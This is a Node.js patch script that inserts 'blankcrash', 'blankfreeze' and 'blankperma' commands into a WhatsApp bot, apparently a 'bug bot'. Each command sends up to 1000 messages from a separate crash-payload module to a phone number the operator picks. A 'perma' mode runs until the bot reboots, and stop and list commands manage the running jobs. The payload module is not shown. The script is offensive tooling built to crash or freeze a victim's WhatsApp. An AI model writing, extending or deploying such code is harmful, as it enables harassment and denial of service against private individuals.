'use strict';
const fs = require('fs');
const { execSync } = require('child_process');
const TARGET = 'daniel.js';
const BACKUP = TARGET + '.bak-blank-' + Date.now();
let src = fs.readFileSync(TARGET, 'utf8');
fs.writeFileSync(BACKUP, src);
let changes = [];

// 1) require bughard-blank
if (!src.includes("require('./bughard-blank')")) {
  const anchor = "const bughard = require('./bughard')";
  if (src.includes(anchor)) {
    src = src.replace(anchor, anchor + "\nconst bugblank = require('./bughard-blank')");
    changes.push('require bughard-blank');
  } else {
    const eol = src.indexOf('\n');
    src = src.slice(0, eol + 1) + "const bugblank = require('./bughard-blank')\n" + src.slice(eol + 1);
    changes.push('require bughard-blank (fallback)');
  }
}

// 2) insert new cases right before the bug menu case
const insertBefore = '            case "bugs":\n            case "bugmenu": {';
const newCases = [
'            case "blankcrash": {',
'                const _bcT = (args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\\D/g, "");',
'                if (!_bcT) return await daddyshy.sendMessage(from, { text: "❌ .blankcrash <number> [count 1-1000]" }, { quoted: msg });',
'                const _bcN = parseInt(args[1]) || 100;',
'                const _bcR = bugblank.start("blankcrash", daddyshy, _bcT + "@s.whatsapp.net", _bcN);',
'                return await daddyshy.sendMessage(from, { text: "⚡ BLANKCRASH -> " + _bcT + "\\nDuration: ~" + Math.round(_bcR.durationMs/60000) + "min\\nJob: " + _bcR.id }, { quoted: msg });',
'            }',
'            case "blankfreeze": {',
'                const _bfT = (args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\\D/g, "");',
'                if (!_bfT) return await daddyshy.sendMessage(from, { text: "❌ .blankfreeze <number> [count 1-1000]" }, { quoted: msg });',
'                const _bfN = parseInt(args[1]) || 500;',
'                const _bfR = bugblank.start("blankfreeze", daddyshy, _bfT + "@s.whatsapp.net", _bfN);',
'                return await daddyshy.sendMessage(from, { text: "🧊 BLANKFREEZE -> " + _bfT + "\\nDuration: ~" + Math.round(_bfR.durationMs/60000) + "min\\nJob: " + _bfR.id }, { quoted: msg });',
'            }',
'            case "blankperma": {',
'                const _bpT = (args[0] || msg.message?.extendedTextMessage?.contextInfo?.participant || "").replace(/\\D/g, "");',
'                if (!_bpT) return await daddyshy.sendMessage(from, { text: "❌ .blankperma <number>" }, { quoted: msg });',
'                const _bpR = bugblank.start("blankperma", daddyshy, _bpT + "@s.whatsapp.net", 1000);',
'                return await daddyshy.sendMessage(from, { text: "💀 BLANKPERMA -> " + _bpT + "\\nRuns until reboot. Stop: .blankstop " + _bpR.id }, { quoted: msg });',
'            }',
'            case "blankstop": {',
'                const _bsId = args[0];',
'                const _bsN = _bsId ? (bugblank.stop(_bsId) ? 1 : 0) : bugblank.stopAll();',
'                return await daddyshy.sendMessage(from, { text: "🛑 Stopped " + _bsN + " job(s)." }, { quoted: msg });',
'            }',
'            case "blanklist": {',
'                const _bl = bugblank.list();',
'                const _blTxt = _bl.length',
'                    ? _bl.map(j => "• " + j.id + "\\n  " + j.type + " -> " + j.target.replace("@s.whatsapp.net","") + "\\n  sent: " + j.sent).join("\\n")',
'                    : "No active blank jobs.";',
'                return await daddyshy.sendMessage(from, { text: "```" + _blTxt + "```" }, { quoted: msg });',
'            }',
''].join('\n');

if (src.includes('case "blankcrash"')) {
  changes.push('cases already present, skipped');
} else if (src.includes(insertBefore)) {
  src = src.replace(insertBefore, newCases + insertBefore);
  changes.push('5 new cases inserted');
} else {
  console.error('ERR: bug menu case marker not found');
  process.exit(1);
}

fs.writeFileSync(TARGET, src);
try {
  execSync('node --check daniel.js', { cwd: __dirname, stdio: 'pipe' });
  console.log('  ✓ SYNTAX OK — ' + changes.join(', '));
  console.log('  ✓ backup: ' + require('path').basename(BACKUP));
} catch (e) {
  fs.copyFileSync(BACKUP, TARGET);
  console.error('  ✗ SYNTAX ERROR — rolled back');
  console.error(e.stderr ? e.stderr.toString() : e.message);
  process.exit(1);
}
